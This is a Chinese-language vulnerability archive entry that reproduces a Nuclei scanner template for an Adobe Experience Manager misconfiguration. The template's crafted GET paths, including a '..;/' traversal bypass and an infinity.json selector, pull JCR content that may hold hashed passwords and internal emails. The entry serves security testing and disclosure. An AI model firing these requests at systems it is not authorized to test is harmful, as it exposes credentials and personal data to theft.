---
title: 'aem-secrets: AEM Secrets - Sensitive Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AEM Secrets
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-secrets.yaml
biupoc_url: https://poc.biu.life/ti/_8Gjnvx542_bLJTzBRANbIC1Uooo1xEeWh8aLmaDshEOMvy-crMce53xtKmF4zK29llucxH6u4XPx2tKEvuL7vMsdVRTLjEUS03-ECU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-secrets.yaml
- https://github.com/boobooHQ/private_templates/blob/main/possible-AEM-secrets.yaml
- https://booboohq.medium.com/unveiling-aem-secrets-my-journey-to-bug-bounty-success-7889f3f15bc0
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/vulnerabilitylabs/aem-hacker
- https://experienceleague.adobe.com/en/docs/experience-manager-learn/cloud-service/developing/advanced/secrets
---

# aem-secrets: AEM Secrets - Sensitive Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_8Gjnvx542_bLJTzBRANbIC1Uooo1xEeWh8aLmaDshEOMvy-crMce53xtKmF4zK29llucxH6u4XPx2tKEvuL7vMsdVRTLjEUS03-ECU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AEM Secrets
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Possible Juicy Files can be discovered at this endpoint. Search / Grep for secrets like hashed passwords ( SHA ) , internal email disclosure etc.

## PoC

```yaml
id: aem-secrets

info:
  name: AEM Secrets - Sensitive Information Disclosure
  author: boobooHQ,j3ssie
  severity: high
  description: |
    Possible Juicy Files can be discovered at this endpoint. Search / Grep for secrets like hashed passwords ( SHA ) , internal email disclosure etc.
  reference:
    - https://www.linkedin.com/feed/update/urn:li:activity:7066003031271616513/
  metadata:
    verified: true
    max-request: 2
  tags: aem,adobe,misconfig,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}//content/dam/formsanddocuments.form.validator.html/home/....children.tidy...infinity..json"
      - "{{BaseURL}}/..;//content/dam/formsanddocuments.form.validator.html/home/....children.tidy...infinity..json"

    headers:
      Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
      Accept-Language: en-US,en;q=0.9,hi;q=0.8
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"jcr:uuid"'
          - '"jcr:createdBy"'
          - '"uri"'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b0a60cfafd4658710b1c380aeabe40e2e83534c71ce61793b4ae0072ffe23da0022100b5e1c96ce0c878453e32f1c91963aef86fe8021825812d2037ff5e3da3aa4021:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-secrets-aem-secrets-sensitive-information-disclosure.yaml`](../../pocs/2025/2025_aem-secrets-aem-secrets-sensitive-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-secrets.yaml
- https://github.com/boobooHQ/private_templates/blob/main/possible-AEM-secrets.yaml
- https://booboohq.medium.com/unveiling-aem-secrets-my-journey-to-bug-bounty-success-7889f3f15bc0
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/vulnerabilitylabs/aem-hacker
- https://experienceleague.adobe.com/en/docs/experience-manager-learn/cloud-service/developing/advanced/secrets
